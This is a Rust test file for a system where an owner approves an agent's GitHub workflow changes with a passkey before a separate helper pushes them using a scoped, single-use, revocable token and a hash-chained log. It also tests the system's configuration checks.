    // rivet: verifies REQ-WFPUSH-001
    // rivet: verifies REQ-WFPUSH-003
    #[tokio::test]
    async fn a_change_moves_only_by_owner_approval_one_helper_claim_and_a_report_that_extends_the_log(
    ) {
        let t = start().await;
        let agent = tok(&t, "agent-1", &["github:token"]);

        // Submit: refused before any git work for these.
        let sub = |repo: &str, base: &str| {
            format!("/api/agents/agent-1/workflow-changes?repo={repo}&base={base}")
        };
        let r = send(&t, &sub("example-org/other", BASE), &agent, "x".into()).await;
        assert_eq!(r.status().as_u16(), 403, "an unassigned repository");
        let r = send(&t, &sub("example-org/secret", BASE), &agent, "x".into()).await;
        assert_eq!(r.status().as_u16(), 403, "a private repository");
        assert!(r.text().await.unwrap().contains("private"));
        let r = send(&t, &sub("example-org/tool", HEAD), &agent, "x".into()).await;
        assert_eq!(r.status().as_u16(), 409, "a stale base");
        let r = send(
            &t,
            &sub("example-org/tool", BASE),
            &agent,
            vec![0u8; 3 * 1024 * 1024].into(),
        )
        .await;
        assert!(
            [413, 400].contains(&r.status().as_u16()),
            "over the size limit"
        );

        // An analysed change, as submit stores it.
        let bundle = b"the bundle bytes".to_vec();
        let id = t
            .svc
            .store
            .insert(
                &NewItem {
                    agent: "agent-1",
                    repo: "example-org/tool",
                    base_branch: "main",
                    base_sha: BASE,
                    head_sha: HEAD,
                    bundle: &bundle,
                    paths: "[\".github/workflows/ci.yml\"]",
                    delta: "[]",
                    diff: "diff",
                },
                warte::hub::now(),
            )
            .await
            .unwrap();

        // Nothing to claim before approval; only the helper may claim.
        let helper = tok(&t, "push-helper", &["push:claim"]);
        let other = tok(&t, "agent-1", &["push:claim"]);
        let claim = "/api/agents/push-helper/workflow-push/claim";
        assert_eq!(
            send(&t, claim, &helper, "".into()).await.status().as_u16(),
            204
        );
        let r = send(
            &t,
            "/api/agents/agent-1/workflow-push/claim",
            &other,
            "".into(),
        )
        .await;
        assert_eq!(r.status().as_u16(), 403, "an agent that is not the helper");
        assert_eq!(
            send(&t, claim, &agent, "".into()).await.status().as_u16(),
            403,
            "no push:claim right"
        );

        // Approval: bound to the challenge, the head and a configured credential.
        let now = warte::hub::now();
        let it = t.svc.store.get(id).await.unwrap();
        let ch = t.svc.store.challenge(&it, now).await.unwrap();
        let (cd, ad, sig) = assertion(&t, &ch, 1);
        let mk = |head: &str, cred: &str| Approve {
            item: id,
            head: head.into(),
            credential_id: cred.into(),
            client_data_json: cd.clone(),
            authenticator_data: ad.clone(),
            signature: sig.clone(),
        };
        let e = approve_inner(&t.svc, &mk(&HEAD[..12], &b64(b"other")), now)
            .await
            .unwrap_err();
        assert!(
            e.1.contains("not a configured approval credential"),
            "{e:?}"
        );
        let e = approve_inner(&t.svc, &mk("3333333333333", &t.cred), now)
            .await
            .unwrap_err();
        assert!(e.1.contains("other content"), "{e:?}");
        // that attempt used the challenge up
        let e = approve_inner(&t.svc, &mk(&HEAD[..12], &t.cred), now)
            .await
            .unwrap_err();
        assert!(e.1.contains("unknown, used or expired"), "{e:?}");
        let ch = t.svc.store.challenge(&it, now).await.unwrap();
        let (cd, ad, sig) = assertion(&t, &ch, 2);
        let good = Approve {
            item: id,
            head: HEAD[..12].into(),
            credential_id: t.cred.clone(),
            client_data_json: cd,
            authenticator_data: ad,
            signature: sig,
        };
        assert_eq!(
            approve_inner(&t.svc, &good, now).await.unwrap(),
            "phone passkey"
        );
        assert_eq!(t.svc.store.get(id).await.unwrap().state, store::APPROVED);

        // The helper claims once and gets a one-repository token of exactly
        // contents, workflows and pull requests write.
        let r = send(&t, claim, &helper, "".into()).await;
        assert_eq!(r.status().as_u16(), 200);
        let c: Value = r.json().await.unwrap();
        assert_eq!(c["sha"], HEAD);
        assert_eq!(c["branch"], format!("agent-wf/{id}"));
        let token = c["token"].as_str().unwrap().to_string();
        let asked = t.gh.lock().unwrap().asked.last().cloned().unwrap();
        assert_eq!(asked["repositories"], json!(["tool"]));
        assert_eq!(
            asked["permissions"],
            json!({"contents": "write", "pull_requests": "write", "workflows": "write"})
        );
        assert_eq!(
            send(&t, claim, &helper, "".into()).await.status().as_u16(),
            204,
            "claimed once"
        );

        // The bundle, only while the claim is live.
        let r = send(
            &t,
            "/api/agents/push-helper/workflow-push/bundle",
            &helper,
            json!({"item": id}).to_string().into(),
        )
        .await;
        assert_eq!(r.bytes().await.unwrap().to_vec(), bundle);

        // A report whose log does not extend the anchor is refused and alarms.
        let anchor = c["log_anchor"].as_str().unwrap().to_string();
        let report = |log: Value, sha: &str| {
            json!({"item": id, "ok": true, "pushed_sha": sha, "revoked": true, "log": log})
                .to_string()
        };
        let bad = json!([{"record": "pushed", "hash": chain("f".repeat(64).as_str(), "pushed")}]);
        let r = send(
            &t,
            "/api/agents/push-helper/workflow-push/report",
            &helper,
            report(bad, HEAD).into(),
        )
        .await;
        assert_eq!(r.status().as_u16(), 409);
        let alarms: Vec<(String,)> =
            sqlx::query_as("SELECT rule FROM security_findings WHERE host = 'warte'")
                .fetch_all(
                    &sqlx::SqlitePool::connect(&format!(
                        "sqlite://{}",
                        t.dir.path().join("state.db").display()
                    ))
                    .await
                    .unwrap(),
                )
                .await
                .unwrap();
        assert!(
            alarms.iter().any(|(r,)| r.contains("does not extend")),
            "{alarms:?}"
        );
        // warte revoked its own copy of the token when the report came in.
        assert!(t.gh.lock().unwrap().revoked.contains(&token));
        assert_eq!(t.svc.live_count(), 0);
        assert_eq!(
            t.svc.store.get(id).await.unwrap().state,
            store::APPROVED,
            "not pushed on a bad log"
        );
        // A report that extends the anchor moves the change to pushed.
        let h1 = chain(&anchor, "claimed");
        let good = json!([
            {"record": "claimed", "hash": h1},
            {"record": "pushed", "hash": chain(&h1, "pushed")}
        ]);
        let r = send(
            &t,
            "/api/agents/push-helper/workflow-push/report",
            &helper,
            report(good, HEAD).into(),
        )
        .await;
        assert_eq!(r.status().as_u16(), 204);
        assert_eq!(t.svc.store.get(id).await.unwrap().state, store::PUSHED);
        assert_eq!(t.svc.store.log_head().await, chain(&h1, "pushed"));
    }

    // rivet: verifies REQ-WFPUSH-001
    #[tokio::test]
    async fn the_helper_refuses_what_it_cannot_check_revokes_and_reports_with_its_log() {
        let t = start().await;
        let now = warte::hub::now();
        let id = t
            .svc
            .store
            .insert(
                &NewItem {
                    agent: "agent-1",
                    repo: "example-org/tool",
                    base_branch: "main",
                    base_sha: BASE,
                    head_sha: HEAD,
                    bundle: b"bundle",
                    paths: "[]",
                    delta: "[]",
                    diff: "",
                },
                now,
            )
            .await
            .unwrap();
        assert!(t.svc.store.approve(id, "phone passkey", now).await);
        let api = t.svc.cfg.api_base.clone();
        let h = warte::wfchange::client::Helper {
            conn: warte::cli::AgentConn {
                url: Some(t.base.clone()),
                ca_cert: None,
                token: Some(tok(&t, "push-helper", &["push:claim"])),
                token_file: None,
            },
            allowed_signers: t.dir.path().join("allowed_signers"),
            scratch: t.dir.path().join("helper-scratch"),
            log: t.dir.path().join("helper.log"),
            // nothing listens here: the base cannot be fetched, so nothing is pushed
            git_base: "https://127.0.0.1:9".into(),
            api_base: api,
        };
        assert_eq!(warte::wfchange::client::once(&h).await, 1);
        let it = t.svc.store.get(id).await.unwrap();
        assert_eq!(it.state, store::RETURNED);
        assert!(it.reason.unwrap().contains("could not be fetched"));
        // the helper revoked its token, and its log extends warte's anchor
        assert!(t
            .gh
            .lock()
            .unwrap()
            .revoked
            .iter()
            .any(|x| x.starts_with("ghs_wf")));
        let local = std::fs::read_to_string(t.dir.path().join("helper.log")).unwrap();
        assert_eq!(local.lines().count(), 3);
        let last: Value = serde_json::from_str(local.lines().last().unwrap()).unwrap();
        assert_eq!(t.svc.store.log_head().await, last["hash"].as_str().unwrap());
        assert_eq!(
            warte::wfchange::client::once(&h).await,
            3,
            "nothing left to do"
        );
    }

    // rivet: verifies REQ-WFPUSH-001
    #[tokio::test]
    async fn a_revocation_that_cannot_be_confirmed_raises_a_critical_finding() {
        let t = start().await;
        let now = warte::hub::now();
        let id = t
            .svc
            .store
            .insert(
                &NewItem {
                    agent: "agent-1",
                    repo: "example-org/tool",
                    base_branch: "main",
                    base_sha: BASE,
                    head_sha: HEAD,
                    bundle: b"b",
                    paths: "[]",
                    delta: "[]",
                    diff: "",
                },
                now,
            )
            .await
            .unwrap();
        // A claim whose token this process does not hold.
        assert!(t.svc.store.claim(id, "push", now - 60).await);
        assert!(!t.svc.store.claim(id, "push", now).await, "single use");
        t.svc.sweep(now).await;
        let rows: Vec<(String, String)> =
            sqlx::query_as("SELECT rule, severity FROM security_findings WHERE host = 'warte'")
                .fetch_all(
                    &sqlx::SqlitePool::connect(&format!(
                        "sqlite://{}",
                        t.dir.path().join("state.db").display()
                    ))
                    .await
                    .unwrap(),
                )
                .await
                .unwrap();
        assert!(
            rows.iter()
                .any(|(r, s)| r.contains("revocation unconfirmed") && s == "critical"),
            "{rows:?}"
        );
        // A token warte holds is revoked by warte after 10 minutes.
        let tok = t
            .svc
            .mint("example-org/tool", id, "merge@1", now)
            .await
            .unwrap();
        t.svc.sweep(now + 601).await;
        assert!(t.gh.lock().unwrap().revoked.contains(&tok));
        assert_eq!(t.svc.live_count(), 0);
    }
}

mod settings {
    use ciborium::value::Value as Cbor;
    use ring::rand::SystemRandom;
    use ring::signature::{EcdsaKeyPair, KeyPair, ECDSA_P256_SHA256_ASN1_SIGNING};
    use warte::wfchange::config::{check_config, WorkflowPushConfig};
    use warte::wfchange::store::Item;
    use warte::wfchange::webauthn::b64;

    fn cose() -> String {
        let rng = SystemRandom::new();
        let pkcs8 = EcdsaKeyPair::generate_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, &rng).unwrap();
        let kp = EcdsaKeyPair::from_pkcs8(&ECDSA_P256_SHA256_ASN1_SIGNING, pkcs8.as_ref(), &rng)
            .unwrap();
        let p = kp.public_key().as_ref().to_vec();
        let v = Cbor::Map(vec![
            (Cbor::Integer(1.into()), Cbor::Integer(2.into())),
            (Cbor::Integer(3.into()), Cbor::Integer((-7).into())),
            (Cbor::Integer((-1).into()), Cbor::Integer(1.into())),
            (Cbor::Integer((-2).into()), Cbor::Bytes(p[1..33].to_vec())),
            (Cbor::Integer((-3).into()), Cbor::Bytes(p[33..65].to_vec())),
        ]);
        let mut out = Vec::new();
        ciborium::into_writer(&v, &mut out).unwrap();
        b64(&out)
    }

    fn base() -> String {
        format!(
            "app_id = 99\napp_slug = \"example-push\"\nkey_path = \"/nonexistent/push.pem\"\nowner_login = \"example-user\"\nhelper_agent = \"push-helper\"\nrp_id = \"warte.example\"\norigin = \"https://warte.example\"\nallowed_signers = \"/nonexistent/signers\"\n[[installation]]\naccount = \"example-org\"\ninstallation_id = 5\n[[approver]]\nid = \"cGhvbmU\"\npublic_key = \"{}\"\nlabel = \"phone passkey\"\n",
            cose()
        )
    }

    fn parse(s: &str) -> Result<WorkflowPushConfig, String> {
        toml::from_str::<WorkflowPushConfig>(s).map_err(|e| e.to_string())
    }

    fn top(line: &str) -> String {
        base().replacen("[[installation]]", &format!("{line}\n[[installation]]"), 1)
    }

    // rivet: verifies REQ-WFPUSH-001
    // rivet: verifies REQ-WFPUSH-006
    #[test]
    fn the_section_is_refused_when_it_could_reach_an_agent_or_accept_a_stranger() {
        parse(&base()).unwrap().check().unwrap();
        let cases: [(&str, &str, &str); 6] = [
            (
                "app_slug = \"example-push\"",
                "app_slug = \"bad slug!\"",
                "app_slug",
            ),
            (
                "origin = \"https://warte.example\"",
                "origin = \"http://warte.example\"",
                "origin",
            ),
            (
                "rp_id = \"warte.example\"",
                "rp_id = \"other.example\"",
                "rp_id",
            ),
            (
                "owner_login = \"example-user\"",
                "owner_login = \"\"",
                "owner_login",
            ),
            (
                "helper_agent = \"push-helper\"",
                "helper_agent = \"\"",
                "helper_agent",
            ),
            ("id = \"cGhvbmU\"", "id = \"not base64!\"", "approver id"),
        ];
        for (from, to, part) in cases {
            let e = parse(&base().replace(from, to))
                .unwrap()
                .check()
                .unwrap_err();
            assert!(e.contains(part), "{to}: {e}");
        }
        let e = parse(&top("git_base = \"http://example.org\""))
            .unwrap()
            .check()
            .unwrap_err();
        assert!(e.contains("git_base"), "{e}");
        let e = parse(&top("max_open = 0")).unwrap().check().unwrap_err();
        assert!(e.contains("limits"), "{e}");
        let b = base();
        let rsa = b.replace(
            &b[b.find("public_key = \"").unwrap()..b.find("label").unwrap()],
            &format!("public_key = \"{}\"\n", {
                let v = Cbor::Map(vec![
                    (Cbor::Integer(1.into()), Cbor::Integer(3.into())),
                    (Cbor::Integer(3.into()), Cbor::Integer((-257).into())),
                ]);
                let mut o = Vec::new();
                ciborium::into_writer(&v, &mut o).unwrap();
                b64(&o)
            }),
        );
        let e = parse(&rsa).unwrap().check().unwrap_err();
        assert!(e.contains("ES256"), "{e}");
        // no approver yet starts, so the first one can be enrolled; every
        // approval is refused until one is listed (the challenge test below)
        let no_approver = &b[..b.find("[[approver]]").unwrap()];
        let c = parse(no_approver).unwrap();
        assert!(c.approvers.is_empty());
        c.check().unwrap();
        assert!(c.approval_ready().unwrap_err().contains("enrol"));
        assert!(parse(&b).unwrap().approval_ready().is_ok());
        assert!(
            parse(&top("surprise = 1")).is_err(),
            "unknown keys are refused"
        );
    }

    // rivet: verifies REQ-WFPUSH-001
    #[test]
    fn the_push_app_must_not_be_the_broker_app() {
        let dir = tempfile::tempdir().unwrap();
        let key = dir.path().join("k.pem");
        std::fs::write(&key, "x").unwrap();
        let mut w = parse(&base()).unwrap();
        w.key_path = dir.path().join("push.pem");
        let broker: warte::ghtoken::GithubAppConfig = toml::from_str(&format!(
            "app_id = 99\ninstallation_id = 1\naccount = \"example-org\"\nkey_path = {:?}\n",
            key.display().to_string()
        ))
        .unwrap();
        let mut c = warte::Config {
            github_app: Some(broker),
            workflow_push: Some(w),
            ..Default::default()
        };
        assert!(check_config(&c)
            .unwrap_err()
            .contains("not be the [github_app] broker App"));
        c.github_app.as_mut().unwrap().app_id = 98;
        check_config(&c).unwrap();
        c.workflow_push.as_mut().unwrap().key_path = key.clone();
        assert!(check_config(&c).unwrap_err().contains("broker App's key"));
    }

    fn item(state: &str, pr: Option<i64>) -> Item {
        Item {
            id: 7,
            agent: "agent-1".into(),
            repo: "example-org/tool".into(),
            base_branch: "main".into(),
            base_sha: "1".repeat(40),
            head_sha: "2".repeat(40),
            bundle_digest: "d".into(),
            paths: "[]".into(),
            delta:
                r#"[{"level":"red","file":"f","what":"w"},{"level":"amber","file":"f","what":"x"}]"#
                    .into(),
            diff: String::new(),
            state: state.into(),
            reason: None,
            created_at: 1000,
            approved_at: None,
            approved_with: None,
            pushed_at: Some(2000),
            pr,
            merged_at: None,
        }
    }

    // rivet: verifies REQ-WFPUSH-005
    #[test]
    fn my_actions_shows_an_approval_and_a_github_review_at_p2() {
        let c = warte::wfchange::view::chores(
            &[
                item("submitted", None),
                item("pushed", Some(12)),
                item("pushed", None),
                item("approved", None),
                item("merged", Some(12)),
            ],
            4000,
        );
        assert_eq!(c.len(), 2);
        assert!(c.iter().all(|x| x.prio.rank == 2 && !x.reversible));
        assert!(c[0].title.contains("approve or refuse workflow change 7"));
        assert!(c[0].why.contains("1 red flags"));
        assert_eq!(c[0].url.as_deref(), Some("workflow-changes?id=7"));
        assert!(c[1].title.contains("review pull request #12"));
        assert_eq!(
            c[1].url.as_deref(),
            Some("https://github.com/example-org/tool/pull/12")
        );
    }
}

// rivet: verifies REQ-WFPUSH-006
#[test]
fn the_push_helper_reads_the_pulseengine_warte_names() {
    let dir = tempfile::tempdir().unwrap();
    let config = warte::Config {
        db_path: dir.path().join("state.db"),
        ca_cert_path: dir.path().join("ca.pem"),
        ca_key_path: dir.path().join("ca-key.pem"),
        ..Default::default()
    };
    let token = warte::auth::mint_agent_token_only(
        &config,
        "push-helper",
        1,
        &["push:claim".to_string()],
        None,
    )
    .unwrap();
    let file = dir.path().join("helper-token");
    std::fs::write(&file, format!("{token}\n")).unwrap();
    let out = std::process::Command::new(env!("CARGO_BIN_EXE_warte"))
        .env_clear()
        .env("HOME", dir.path())
        .env("PULSEENGINE_WARTE_URL", "http://127.0.0.1:9")
        .env("PULSEENGINE_WARTE_TOKEN_FILE", &file)
        .args(["push-helper", "--once", "--allowed-signers"])
        .arg(dir.path().join("signers"))
        .arg("--scratch")
        .arg(dir.path().join("scratch"))
        .arg("--log")
        .arg(dir.path().join("push.log"))
        .output()
        .unwrap();
    let err = String::from_utf8_lossy(&out.stderr);
    // it found the URL and the token from the PULSEENGINE_* names and tried
    // to reach warte; without them it would ask for --token-file
    assert!(err.contains("could not be reached"), "{err}");
    assert!(!err.contains("--token-file"), "{err}");
    assert_eq!(out.status.code(), Some(2), "{err}");
}

// rivet: verifies REQ-WFPUSH-001
#[test]
fn a_workflow_whose_name_cannot_be_read_is_flagged_red() {
    use warte::wfchange::delta::{delta, Change, Level};
    let flags = delta(&[Change {
        path: ".github/workflows/\u{fffd}.yml",
        old: None,
        new: None,
    }]);
    assert!(flags
        .iter()
        .any(|f| f.level == Level::Red && f.what.contains("cannot be read")));
}
